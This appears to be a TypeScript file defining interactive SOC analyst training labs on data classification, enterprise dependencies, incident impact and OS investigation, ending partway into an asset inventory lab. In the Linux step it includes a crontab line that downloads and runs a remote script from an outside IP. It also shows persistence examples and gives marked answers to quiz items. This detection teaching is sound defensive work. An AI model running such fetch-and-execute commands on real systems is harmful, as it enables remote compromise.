// SHADOWXLAB - SOC Foundation Labs (Modules 1-6)
// Stateful, interactive, validated labs with guided → independent progression
// SHADOWXLAB® Enterprise Cybersecurity Skill Simulator
// Designed & Orchestrated by Naveen Kumar Yadav Loya
import { LabDefinition } from './LabEngine';

// ============================================================
// MODULE 1: Companies, Data & SOC — 3 additional labs
// ============================================================

export const module1AdditionalLabs: LabDefinition[] = [
  // Lab 3: Data Classification Simulator (Guided)
  {
    id: 'lab-m1-data-classification',
    title: 'Data Classification Engine – Classify, Protect, Comply',
    description: 'Classify enterprise data assets by sensitivity, map them to regulatory requirements, and assign protection levels. Wrong classification leads to compliance gaps or operational disruption.',
    moduleId: 1,
    difficulty: 'beginner',
    duration: 30,
    objectives: [
      'Apply data classification labels accurately',
      'Map data types to regulatory frameworks',
      'Understand consequences of misclassification',
      'Prioritize protection based on business value'
    ],
    prerequisites: [],
    passingScore: 70,
    tags: ['classification', 'data', 'compliance', 'dpdp', 'pci-dss'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Data Classification Framework',
        instruction: 'Organizations classify data into tiers to prioritize protection:\n\n• PUBLIC — Annual reports, marketing materials\n• INTERNAL — Org charts, internal memos\n• CONFIDENTIAL — Employee salaries, strategy docs\n• RESTRICTED — Payment card data, health records, PII under DPDP Act\n\nHigher classification = stricter controls = higher cost of breach.',
        learningOutcome: 'Understand the four-tier classification model',
        terminalOutput: [
          '[CLASSIFY] TechCorp Data Classification Policy v3.1',
          '[CLASSIFY] Total data assets to classify: 12',
          '[CLASSIFY] Regulatory exposure: DPDP Act, PCI-DSS, IT Act 2000',
          '[CLASSIFY] Your task: Classify accurately or face compliance gaps'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'The Classification Decision Matrix',
        instruction: 'Classification depends on three factors:\n\n1. REGULATORY OBLIGATION — Is the data covered by law?\n   → PCI-DSS (payment cards), DPDP Act (personal data), HIPAA (health)\n2. BUSINESS IMPACT — Revenue loss if exposed/lost?\n   → High impact = higher classification\n3. RECOVERY DIFFICULTY — Can it be recreated?\n   → Impossible to recreate = higher classification\n\nAlways classify UP if uncertain — over-protection is safer than under-protection.',
        learningOutcome: 'Apply the three-factor classification decision matrix',
        terminalOutput: [
          '[MATRIX] Factor 1: Regulatory obligation check',
          '[MATRIX] Factor 2: Business impact assessment',
          '[MATRIX] Factor 3: Recovery difficulty rating',
          '[MATRIX] Rule: When in doubt, classify UP'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Classify: Customer Email Addresses',
        instruction: 'Asset: Database table containing 150,000 customer email addresses used for order confirmations and marketing.\n\nFactors:\n• DPDP Act classifies email as "personal data"\n• Breach requires notification within 72 hours\n• Can be used for phishing if exposed\n\nWhat classification?',
        validation: {
          type: 'select',
          options: [
            { id: 'confidential', label: 'CONFIDENTIAL — Personal data under DPDP', isCorrect: true },
            { id: 'public', label: 'PUBLIC — Everyone has email addresses', isCorrect: false },
            { id: 'internal', label: 'INTERNAL — Used for business operations', isCorrect: false },
            { id: 'restricted', label: 'RESTRICTED — Maximum protection needed', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Email addresses are personal data under DPDP Act. CONFIDENTIAL with breach notification obligations.',
            incorrect: 'Emails are personal data regulated by DPDP Act. Not public, and RESTRICTED is for highly regulated data like payment cards.'
          }
        },
        learningOutcome: 'Classify personal data under Indian data protection law',
        consequence: {
          correct: { message: 'Correct classification — compliance maintained', terminalOutput: ['[CLASSIFY] ✓ customer_emails → CONFIDENTIAL', '[COMPLY] DPDP Act obligations mapped'] },
          incorrect: { message: 'Misclassification — potential DPDP violation', riskScoreChange: 10 }
        }
      },
      {
        id: 3,
        phase: 'guided',
        title: 'Classify: Credit Card Numbers',
        instruction: 'Asset: Stored credit card numbers with CVVs for recurring billing.\n\nFactors:\n• PCI-DSS mandatory compliance\n• Non-compliance = ₹2-4 Crore fines + loss of payment processing\n• Cannot be regenerated if stolen\n\nWhat classification?',
        validation: {
          type: 'select',
          options: [
            { id: 'restricted', label: 'RESTRICTED — PCI-DSS regulated, highest impact', isCorrect: true },
            { id: 'confidential', label: 'CONFIDENTIAL — Important but not critical', isCorrect: false },
            { id: 'internal', label: 'INTERNAL — Only finance team accesses', isCorrect: false },
            { id: 'public', label: 'PUBLIC — Needed for transactions', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Payment card data = RESTRICTED. PCI-DSS mandates specific controls including encryption, access limits, and audit logging.',
            incorrect: 'Payment card data has the strictest regulatory requirements. PCI-DSS non-compliance can shut down payment processing.'
          }
        },
        learningOutcome: 'Identify PCI-DSS regulated data',
        consequence: {
          correct: { message: 'PCI-DSS compliance maintained', terminalOutput: ['[CLASSIFY] ✓ payment_cards → RESTRICTED', '[PCI-DSS] Controls: Encryption, tokenization, access logging'] },
          incorrect: { message: 'Under-classified payment data — audit failure risk', riskScoreChange: 15 }
        }
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Classify: Company Marketing Brochure',
        instruction: 'Asset: PDF brochure describing TechCorp\'s services, posted on the public website.\n\nFactors:\n• Already publicly available\n• No regulatory obligation\n• Zero business impact if "leaked"\n\nWhat classification?',
        validation: {
          type: 'select',
          options: [
            { id: 'public', label: 'PUBLIC — Already publicly available, no sensitivity', isCorrect: true },
            { id: 'internal', label: 'INTERNAL — Company document', isCorrect: false },
            { id: 'confidential', label: 'CONFIDENTIAL — Company IP', isCorrect: false },
            { id: 'restricted', label: 'RESTRICTED — Protect everything', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Already public = PUBLIC classification. Over-classifying wastes security resources.',
            incorrect: 'If it\'s already on the public website, classifying it higher wastes resources on unnecessary controls.'
          }
        },
        learningOutcome: 'Avoid over-classification of non-sensitive data',
        consequence: {
          correct: { message: 'Efficient classification — resources focused where needed', terminalOutput: ['[CLASSIFY] ✓ marketing_brochure → PUBLIC'] },
          incorrect: { message: 'Over-classification wastes security budget', riskScoreChange: 3 }
        }
      },
      {
        id: 5,
        phase: 'hands_on',
        title: 'Bulk Classification Challenge',
        instruction: 'Classify these remaining assets. Which one is INCORRECTLY classified below?\n\n• Employee salary database → CONFIDENTIAL\n• Server room access logs → INTERNAL\n• Customer Aadhaar numbers → RESTRICTED\n• Product pricing (public website) → PUBLIC\n• Board meeting minutes → CONFIDENTIAL',
        validation: {
          type: 'select',
          options: [
            { id: 'access_logs', label: 'Server room access logs should be CONFIDENTIAL, not INTERNAL', isCorrect: true },
            { id: 'salary', label: 'Salary database should be RESTRICTED', isCorrect: false },
            { id: 'aadhaar', label: 'Aadhaar numbers should be CONFIDENTIAL', isCorrect: false },
            { id: 'pricing', label: 'Product pricing should be INTERNAL', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Physical access logs are security evidence. They reveal who accessed critical infrastructure — CONFIDENTIAL at minimum.',
            incorrect: 'Think about which classification doesn\'t match the data\'s security relevance. Access logs reveal security-critical information.'
          }
        },
        learningOutcome: 'Identify misclassifications in bulk data inventories',
        consequence: {
          correct: { message: 'Misclassification caught — security gap prevented', terminalOutput: ['[AUDIT] Classification review: 1 error corrected'] },
          incorrect: { message: 'Misclassification missed — security gap persists', riskScoreChange: 8 }
        },
        timeLimit: 90
      },
      {
        id: 6,
        phase: 'interpret',
        title: 'Misclassification Consequences',
        instruction: 'A junior analyst classified ALL data as INTERNAL "to keep it simple."\n\nConsequences:\n• Payment card data lacks PCI-DSS controls → Audit failure\n• Customer PII lacks DPDP Act protections → Legal liability\n• Public data gets unnecessary restrictions → Productivity loss\n• Security budget wasted on low-risk items → Under-protection of critical assets\n\nClassification drives EVERY security decision downstream.',
        learningOutcome: 'Understand cascading impact of classification errors',
        terminalOutput: [
          '[AUDIT] CLASSIFICATION REVIEW RESULTS',
          '[FAIL] Payment cards: Missing PCI-DSS controls',
          '[FAIL] Customer PII: Missing DPDP protections',
          '[WARN] Public data: Over-protected, wasting resources',
          '[IMPACT] Estimated compliance gap: ₹3.5 Crore exposure'
        ]
      },
      {
        id: 7,
        phase: 'takeaway',
        title: 'Classification Mastery Complete',
        instruction: 'You now understand enterprise data classification.\n\nKEY LESSONS:\n✓ Four tiers: Public, Internal, Confidential, Restricted\n✓ Classification drives protection controls\n✓ Regulatory data = automatic high classification\n✓ Under-classification = compliance failure\n✓ Over-classification = resource waste\n✓ When in doubt, classify UP\n\nEvery data breach starts with a classification failure.',
        learningOutcome: 'Apply data classification to enterprise data assets',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Data Classification Engine',
          '[LAB] =============================================',
          '[LAB] Assets classified: 12',
          '[LAB] Compliance gaps identified: 1',
          '[LAB] Achievement: Data Guardian 🛡️',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 4: Virtual Company Tour (Guided)
  {
    id: 'lab-m1-virtual-company-tour',
    title: 'Virtual Company Tour – Map the Digital Enterprise',
    description: 'Walk through TechCorp\'s departments, systems, and data flows. Identify critical assets, dependencies, and single points of failure that a SOC analyst must understand.',
    moduleId: 1,
    difficulty: 'beginner',
    duration: 25,
    objectives: [
      'Map organizational departments to IT systems',
      'Identify critical dependencies and single points of failure',
      'Understand data flow between business units',
      'Connect business functions to SOC monitoring priorities'
    ],
    prerequisites: [],
    passingScore: 70,
    tags: ['enterprise', 'infrastructure', 'mapping', 'dependencies'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'The Enterprise as a System',
        instruction: 'An enterprise is an interconnected system of departments, people, data, and technology. As a SOC analyst, you must understand:\n\n• Which departments depend on which systems\n• Where the most valuable data lives\n• What happens when a system goes down\n• Which failures cascade across the organization\n\nThis knowledge drives your triage priorities.',
        learningOutcome: 'Understand the enterprise as an interconnected system',
        terminalOutput: [
          '[TOUR] Welcome to TechCorp Industries',
          '[TOUR] Departments: 8 | Systems: 23 | Data stores: 15',
          '[TOUR] Your mission: Map critical dependencies'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'Department Dependency Map',
        instruction: 'TechCorp departments and their primary systems:\n\n• FINANCE → ERP (SAP), Payment Gateway, Banking Portal\n• SALES → CRM (Salesforce), E-commerce Platform\n• HR → HRMS, Payroll System, Employee Portal\n• IT → Active Directory, Email (M365), SIEM\n• OPERATIONS → Inventory System, Supply Chain Portal\n• CUSTOMER SERVICE → Ticketing System, CRM, Phone System\n• LEGAL → Document Management, Compliance Platform\n• EXECUTIVE → BI Dashboard, Board Portal\n\nNotice: Multiple departments share the CRM and Active Directory.',
        learningOutcome: 'Map departments to their critical IT systems',
        terminalOutput: [
          '[MAP] Dependency analysis running...',
          '[MAP] Shared systems: Active Directory (ALL), CRM (3 depts)',
          '[MAP] Single points of failure: 4 identified',
          '[MAP] Critical path: AD → Email → Every department'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Identify the Biggest Single Point of Failure',
        instruction: 'Which system, if compromised, would affect the MOST departments simultaneously?\n\n• ERP (SAP) — Finance, Operations\n• Active Directory — ALL departments\n• CRM (Salesforce) — Sales, Customer Service, Marketing\n• Email (M365) — ALL departments',
        validation: {
          type: 'select',
          options: [
            { id: 'ad', label: 'Active Directory — Authentication for every system and user', isCorrect: true },
            { id: 'email', label: 'Email — All departments use it', isCorrect: false },
            { id: 'erp', label: 'ERP — Core financial system', isCorrect: false },
            { id: 'crm', label: 'CRM — Customer-facing', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Active Directory controls authentication for EVERY user and EVERY system. Compromise AD = compromise everything.',
            incorrect: 'While important, think about what system controls access to ALL other systems. Without authentication, nothing works.'
          }
        },
        learningOutcome: 'Identify highest-impact single points of failure',
        consequence: {
          correct: { message: 'Critical asset identified', terminalOutput: ['[SOC] Priority 1 monitoring: Active Directory', '[SOC] AD compromise = total enterprise compromise'] },
          incorrect: { message: 'Missed the most critical asset', riskScoreChange: 5 }
        }
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Data Flow: Customer Order',
        instruction: 'A customer places an order. Trace the data flow:\n\n1. Customer enters details on E-commerce Portal\n2. Payment processed via Payment Gateway\n3. Order recorded in ERP\n4. Inventory updated in Operations system\n5. Confirmation email sent via M365\n\nIf the Payment Gateway goes down, what is the IMMEDIATE business impact?',
        validation: {
          type: 'select',
          options: [
            { id: 'revenue', label: 'All online sales stop — direct revenue loss', isCorrect: true },
            { id: 'partial', label: 'Orders continue but payment is delayed', isCorrect: false },
            { id: 'none', label: 'Minimal — other payment methods available', isCorrect: false },
            { id: 'inventory', label: 'Inventory system becomes inaccurate', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! No payment processing = no completed transactions = revenue stops immediately.',
            incorrect: 'Without the payment gateway, no transaction can complete. Revenue stops instantly.'
          }
        },
        learningOutcome: 'Trace data flows and identify revenue-critical dependencies',
        consequence: {
          correct: { message: 'Impact correctly assessed', terminalOutput: ['[FINANCE] Payment Gateway: Revenue-critical system', '[SLA] Maximum acceptable downtime: 15 minutes'] },
          incorrect: { message: 'Underestimated payment system criticality', riskScoreChange: 5 }
        }
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Prioritize SOC Monitoring',
        instruction: 'You have limited monitoring capacity. Rank these systems by SOC monitoring priority:\n\nWhich system should have the HIGHEST alerting priority?',
        validation: {
          type: 'select',
          options: [
            { id: 'ad', label: 'Active Directory — Controls all access', isCorrect: true },
            { id: 'printer', label: 'Office printers — Used by everyone daily', isCorrect: false },
            { id: 'wiki', label: 'Internal wiki — Knowledge management', isCorrect: false },
            { id: 'hr', label: 'HR portal — Employee self-service', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! AD compromise = everything compromised. SOC monitoring must prioritize identity systems.',
            incorrect: 'Prioritize by impact of compromise. Which system, if attacked, causes maximum damage?'
          }
        },
        learningOutcome: 'Prioritize monitoring based on business criticality'
      },
      {
        id: 5,
        phase: 'interpret',
        title: 'Build Your Monitoring Priority List',
        instruction: 'Based on your tour, TechCorp\'s SOC monitoring priorities should be:\n\n1. Active Directory (identity — controls all access)\n2. Payment Gateway (revenue — direct money flow)\n3. E-commerce Portal (customer-facing — reputation)\n4. ERP/SAP (operations — business continuity)\n5. Email/M365 (communication — coordination)\n\nNotice: Priority follows BUSINESS IMPACT, not technical complexity.\n\nThis is how SOC analysts think — business first, technology second.',
        learningOutcome: 'Create monitoring priorities based on business impact',
        terminalOutput: [
          '[SOC] Monitoring Priority Matrix',
          '[P1] Active Directory — Identity compromise = total compromise',
          '[P2] Payment Gateway — Revenue-critical, 15-min SLA',
          '[P3] E-commerce Portal — Customer-facing, reputation risk',
          '[P4] ERP/SAP — Operations backbone',
          '[P5] Email/M365 — Communication infrastructure'
        ]
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'Enterprise Mapping Complete',
        instruction: 'You now understand TechCorp\'s digital enterprise.\n\nKEY LESSONS:\n✓ Every department depends on IT systems\n✓ Active Directory is the master key — protect it first\n✓ Data flows reveal critical dependencies\n✓ SOC priorities follow business impact, not technical complexity\n✓ Single points of failure are your biggest risks\n\nAs a SOC analyst, you defend the BUSINESS, not just the systems.',
        learningOutcome: 'Map enterprise systems to SOC monitoring priorities',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Virtual Company Tour',
          '[LAB] =============================================',
          '[LAB] Systems mapped: 23',
          '[LAB] Dependencies identified: 15',
          '[LAB] Achievement: Enterprise Architect 🏢',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 5: Independent Test — Incident Impact Assessment (NO guidance)
  {
    id: 'lab-m1-incident-impact-test',
    title: 'TEST: Incident Impact Assessment — No Guidance',
    description: 'INDEPENDENT TEST. A cyber incident hits TechCorp. Assess business impact, classify affected data, route to correct teams, and report to executives. No hints. Consequences persist.',
    moduleId: 1,
    difficulty: 'beginner',
    duration: 35,
    objectives: [
      'Independently assess incident business impact',
      'Classify affected data correctly',
      'Route incident to correct teams',
      'Communicate impact to executives'
    ],
    prerequisites: ['Module 1 Labs 1-4'],
    passingScore: 75,
    tags: ['test', 'independent', 'impact', 'classification', 'routing'],
    steps: [
      {
        id: 0,
        phase: 'hands_on',
        title: 'Incoming Incident',
        instruction: 'ALERT: TechCorp\'s HR database server is unresponsive. Initial report indicates potential unauthorized access.\n\nServer contains:\n• 2,500 employee records (names, Aadhaar, salaries)\n• Performance reviews\n• Medical insurance claims\n\nWhat is the CORRECT data classification of the compromised data?',
        validation: {
          type: 'select',
          options: [
            { id: 'restricted', label: 'RESTRICTED — Aadhaar numbers and medical data are regulated PII', isCorrect: true },
            { id: 'confidential', label: 'CONFIDENTIAL — Employee data is sensitive', isCorrect: false },
            { id: 'internal', label: 'INTERNAL — HR department data', isCorrect: false },
            { id: 'mixed', label: 'MIXED — Different classifications for each type', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct. Aadhaar numbers and medical data elevate the entire dataset to RESTRICTED. Classification follows the highest-sensitivity element.',
            incorrect: 'When a dataset contains ANY restricted elements (Aadhaar, medical), the entire dataset inherits RESTRICTED classification.'
          }
        },
        learningOutcome: 'Classify mixed datasets by highest sensitivity element',
        consequence: {
          correct: { message: 'Classification correct', terminalOutput: ['[CLASSIFY] HR Database → RESTRICTED'] },
          incorrect: { message: 'Under-classification — compliance team not alerted', riskScoreChange: 15 }
        },
        timeLimit: 60
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Team Routing',
        instruction: 'The server is unresponsive AND there\'s evidence of unauthorized access. Which teams need to be involved IMMEDIATELY?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'soc', label: 'SOC — Unauthorized access is a security event', isCorrect: true },
            { id: 'it', label: 'IT — Server needs to be restored', isCorrect: true },
            { id: 'noc', label: 'NOC — Server availability issue', isCorrect: false },
            { id: 'legal', label: 'Legal — Aadhaar data potentially exposed', isCorrect: true },
            { id: 'marketing', label: 'Marketing — PR preparation', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct. SOC for security investigation, IT for restoration, Legal for regulatory obligations.',
            incorrect: 'Think: Who investigates the breach? Who restores the system? Who handles regulatory requirements?',
            partial: 'Partially correct. Consider all teams with immediate obligations.'
          }
        },
        learningOutcome: 'Route incidents to correct teams under pressure',
        consequence: {
          correct: { message: 'All required teams notified', terminalOutput: ['[ROUTE] SOC: Investigating unauthorized access', '[ROUTE] IT: Assessing server recovery', '[ROUTE] Legal: Reviewing DPDP obligations'] },
          incorrect: { message: 'Critical team not notified — response delayed', riskScoreChange: 10, alertsChange: 1 }
        },
        timeLimit: 45
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Compliance Clock',
        instruction: 'Investigation confirms: 2,500 employee Aadhaar numbers were accessed by an external attacker.\n\nWhat is the FIRST compliance action?',
        validation: {
          type: 'select',
          options: [
            { id: 'certin', label: 'Report to CERT-In within 6 hours', isCorrect: true },
            { id: 'employees', label: 'Notify all 2,500 employees immediately', isCorrect: false },
            { id: 'police', label: 'File FIR with cyber police', isCorrect: false },
            { id: 'insurance', label: 'Contact cyber insurance provider', isCorrect: false }
          ],
          feedback: {
            correct: 'CERT-In 6-hour notification is the most time-critical obligation. Employee notification and other actions follow.',
            incorrect: 'Check regulatory timelines. CERT-In has the shortest mandatory reporting window in India.'
          }
        },
        learningOutcome: 'Identify and act on the most time-critical compliance obligation',
        consequence: {
          correct: { message: 'CERT-In deadline tracked', terminalOutput: ['[COMPLIANCE] CERT-In notification: Clock started', '[COMPLIANCE] Deadline: 6 hours from detection'] },
          incorrect: { message: 'CERT-In deadline missed — regulatory penalty', riskScoreChange: 20, slaImpact: 'breach' }
        },
        timeLimit: 30
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Revenue Impact',
        instruction: 'Impact assessment:\n\n• HR system down: Payroll processing blocked (payday in 2 days)\n• 2,500 employees affected\n• Investigation requires server isolation (48 hours minimum)\n• Manual payroll backup: ₹5 Lakh cost + 24 hours delay\n• Employee trust damage: Immeasurable\n\nWhat do you tell the CFO about the financial impact?',
        validation: {
          type: 'select',
          options: [
            { id: 'complete', label: '₹5L backup cost + potential DPDP fines (up to ₹250 Crore) + employee trust damage + legal fees', isCorrect: true },
            { id: 'backup', label: '₹5 Lakh for manual payroll — manageable', isCorrect: false },
            { id: 'unknown', label: 'Too early to estimate — need more investigation', isCorrect: false },
            { id: 'minimal', label: 'Minimal — HR data isn\'t revenue-critical', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct. Complete picture includes immediate costs, regulatory exposure, and intangible damage. CFOs need the full picture.',
            incorrect: 'Executives need the COMPLETE financial picture, including worst-case regulatory exposure.'
          }
        },
        learningOutcome: 'Compile comprehensive financial impact assessment under pressure',
        consequence: {
          correct: { message: 'CFO fully informed — appropriate resources allocated', terminalOutput: ['[EXEC] CFO briefed: Full impact ₹5L to ₹250Cr range', '[EXEC] Emergency budget approved'] },
          incorrect: { message: 'CFO under-informed — insufficient response resources', riskScoreChange: 10 }
        },
        timeLimit: 60
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Executive Summary',
        instruction: 'Board meeting in 30 minutes. The CEO asks: "One sentence — how bad is this?"\n\nChoose the most appropriate response:',
        validation: {
          type: 'select',
          options: [
            { id: 'balanced', label: '2,500 employees\' personal data was accessed by an external attacker; we\'ve contained it, notified CERT-In, and are assessing full exposure', isCorrect: true },
            { id: 'technical', label: 'The HR SQL server was compromised via CVE-2024-1234 through an unpatched Apache endpoint', isCorrect: false },
            { id: 'panic', label: 'We\'ve been hacked, all employee data is on the dark web, we\'re facing ₹250 Crore in fines', isCorrect: false },
            { id: 'dismiss', label: 'Minor IT issue, HR server had a glitch, nothing to worry about', isCorrect: false }
          ],
          feedback: {
            correct: 'Perfect. Factual, proportionate, shows action taken. This is how security professionals communicate to executives.',
            incorrect: 'Executive communication: State what happened, what you\'ve done, and what\'s next. No jargon, no panic, no dismissal.'
          }
        },
        learningOutcome: 'Communicate security incidents to executives effectively',
        consequence: {
          correct: { message: 'Board confidence maintained', terminalOutput: ['[EXEC] CEO satisfied with response clarity', '[EXEC] Board authorizes full incident response'] },
          incorrect: { message: 'Board loses confidence in security team', riskScoreChange: 15 }
        },
        timeLimit: 45
      },
      {
        id: 5,
        phase: 'takeaway',
        title: 'TEST COMPLETE — Assessment',
        instruction: 'Independent assessment results compiled.\n\nThis test evaluated:\n✓ Data classification under pressure\n✓ Multi-team routing decisions\n✓ Compliance deadline awareness\n✓ Financial impact communication\n✓ Executive-level reporting\n\nEvery decision had consequences. In a real SOC, there are no retakes.',
        learningOutcome: 'Demonstrate independent incident impact assessment capability',
        terminalOutput: [
          '[TEST] =============================================',
          '[TEST] INDEPENDENT TEST COMPLETE',
          '[TEST] Module 1: Companies, Data & SOC',
          '[TEST] =============================================',
          '[TEST] No guidance was provided.',
          '[TEST] Your decisions shaped the outcome.',
          '[TEST] Achievement: Independent Operator 🎖️',
          '[TEST] ============================================='
        ]
      }
    ]
  }
];

// ============================================================
// MODULE 2: Computers, Servers & OS — 3 additional labs
// ============================================================

export const module2AdditionalLabs: LabDefinition[] = [
  // Lab 2: OS Navigation — Windows vs Linux (Guided)
  {
    id: 'lab-m2-os-navigation',
    title: 'OS Navigation — Windows vs Linux for SOC Analysts',
    description: 'Navigate Windows and Linux systems to find security-relevant information. Locate user accounts, running services, scheduled tasks, and startup programs.',
    moduleId: 2,
    difficulty: 'beginner',
    duration: 30,
    objectives: [
      'Navigate Windows security-relevant locations',
      'Navigate Linux security-relevant locations',
      'Find evidence of persistence mechanisms',
      'Identify security-relevant system information'
    ],
    prerequisites: [],
    passingScore: 70,
    tags: ['os', 'windows', 'linux', 'navigation', 'persistence'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Why SOC Analysts Need OS Knowledge',
        instruction: 'Attackers operate INSIDE operating systems. To catch them, you need to know:\n\n• Where to find user accounts and login history\n• Where persistence mechanisms hide\n• Where malware drops files\n• How to check running services\n• Where logs are stored\n\nIf you don\'t know what\'s normal, you can\'t find what\'s abnormal.',
        learningOutcome: 'Understand why OS knowledge is critical for SOC work',
        terminalOutput: [
          '[OS] SOC Analyst OS Investigation Toolkit',
          '[OS] Platform: Windows Server 2019 + Ubuntu 22.04',
          '[OS] Your task: Find security-relevant artifacts'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'Windows: Critical Security Locations',
        instruction: 'Key Windows locations for SOC analysts:\n\n• C:\\Windows\\System32 — System binaries (malware mimics these)\n• C:\\Users\\*\\AppData — User-specific app data (malware drops here)\n• C:\\Windows\\Temp — Temporary files (malware staging area)\n• Registry: HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run — Startup persistence\n• Event Viewer — Security, System, Application logs\n• Task Scheduler — Scheduled persistence',
        learningOutcome: 'Know critical Windows security investigation locations',
        terminalOutput: [
          '[WIN] Critical paths loaded...',
          '[WIN] System32: 3,847 files (baseline)',
          '[WIN] AppData: User-specific artifacts',
          '[WIN] Registry Run keys: 12 entries',
          '[WIN] Scheduled Tasks: 34 active'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Find the Persistence Mechanism',
        instruction: 'An analyst found this Registry entry:\n\nHKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n  Name: "WindowsUpdate"\n  Value: "C:\\Users\\Public\\svchost.exe"\n\nIs this legitimate?',
        validation: {
          type: 'select',
          options: [
            { id: 'malicious', label: 'MALICIOUS — svchost.exe should NOT be in C:\\Users\\Public\\', isCorrect: true },
            { id: 'legit', label: 'LEGITIMATE — WindowsUpdate is a real service', isCorrect: false },
            { id: 'uncertain', label: 'UNCERTAIN — Need more information', isCorrect: false },
            { id: 'normal', label: 'NORMAL — svchost.exe is a system process', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Real svchost.exe lives in C:\\Windows\\System32. Finding it in C:\\Users\\Public\\ is a classic malware persistence technique.',
            incorrect: 'Check the file path. Real Windows system files have specific locations. C:\\Users\\Public\\ is NOT where svchost.exe belongs.'
          }
        },
        learningOutcome: 'Detect persistence via Registry Run keys',
        consequence: {
          correct: { message: 'Persistence mechanism identified', terminalOutput: ['[EDR] Registry persistence detected', '[EDR] Fake svchost.exe in user directory'] },
          incorrect: { message: 'Persistence mechanism missed — malware survives reboot', riskScoreChange: 10 }
        }
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Linux: Critical Security Locations',
        instruction: 'Key Linux locations for SOC analysts:\n\n• /var/log/ — System and application logs\n• /etc/passwd — User accounts\n• /etc/crontab — Scheduled tasks\n• /tmp/ — World-writable temp directory (malware staging)\n• ~/.ssh/authorized_keys — SSH access persistence\n\nYou find a new entry in /etc/crontab:\n*/5 * * * * root curl http://185.220.101.45/update.sh | bash\n\nWhat does this mean?',
        validation: {
          type: 'select',
          options: [
            { id: 'c2', label: 'Malicious — Downloads and executes remote script every 5 minutes', isCorrect: true },
            { id: 'update', label: 'Legitimate — Automated system update', isCorrect: false },
            { id: 'monitoring', label: 'Monitoring — Health check script', isCorrect: false },
            { id: 'backup', label: 'Backup — Scheduled backup job', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Downloading and piping to bash from an external IP every 5 minutes = C2 beacon. Classic Linux persistence.',
            incorrect: 'Legitimate updates never curl from raw IPs and pipe to bash. This is command-and-control persistence.'
          }
        },
        learningOutcome: 'Detect crontab-based persistence on Linux',
        consequence: {
          correct: { message: 'Linux persistence found', terminalOutput: ['[LINUX] Crontab C2 beacon detected', '[LINUX] Interval: Every 5 minutes', '[LINUX] C2 server: 185.220.101.45'] },
          incorrect: { message: 'C2 beacon continues operating', alertsChange: 2, riskScoreChange: 15 }
        }
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Identify the Anomaly',
        instruction: 'System inventory check reveals:\n\nUser accounts on Windows Server:\n• Administrator (built-in)\n• svc_backup (service account)\n• john.doe (domain user)\n• support$ ($ suffix, created yesterday at 02:00 AM)\n\nWhich account is suspicious?',
        validation: {
          type: 'select',
          options: [
            { id: 'support', label: 'support$ — Hidden account ($ suffix), created at 2 AM', isCorrect: true },
            { id: 'admin', label: 'Administrator — Could be compromised', isCorrect: false },
            { id: 'svc', label: 'svc_backup — Service accounts can be risky', isCorrect: false },
            { id: 'john', label: 'john.doe — Could be insider threat', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! The $ suffix hides accounts from net user command. Created at 2 AM = after-hours activity. Classic attacker backdoor.',
            incorrect: 'Look for anomalies: unusual naming conventions, odd creation times, hidden attributes.'
          }
        },
        learningOutcome: 'Identify hidden user accounts as persistence indicators',
        consequence: {
          correct: { message: 'Backdoor account detected', terminalOutput: ['[ALERT] Hidden account: support$', '[ALERT] Created: 02:00 AM (off-hours)', '[ALERT] Action: Disable and investigate'] },
          incorrect: { message: 'Backdoor account remains active', riskScoreChange: 12 }
        },
        timeLimit: 60
      },
      {
        id: 5,
        phase: 'takeaway',
        title: 'OS Navigation Complete',
        instruction: 'OS investigation skills acquired:\n\n✓ Windows: Registry Run keys, AppData, Scheduled Tasks\n✓ Linux: crontab, authorized_keys, /tmp\n✓ File paths matter — wrong location = malware\n✓ Hidden accounts ($) are attacker favorites\n✓ Off-hours changes are suspicious\n\nKnowing the OS is knowing where attackers hide.',
        learningOutcome: 'Navigate both Windows and Linux for security investigation',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: OS Navigation',
          '[LAB] =============================================',
          '[LAB] Persistence mechanisms found: 3',
          '[LAB] Achievement: OS Navigator 💻',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 3: Asset Inventory & Management (Guided)
  {
    id: 'lab-m2-asset-inventory',
    title: 'Asset Inventory — Know What You\'re Defending',
    description: 'Build a security asset inventory. Identify managed vs unmanaged devices, categorize by criticality, and spot shadow IT that creates blind spots.',
    moduleId: 2,
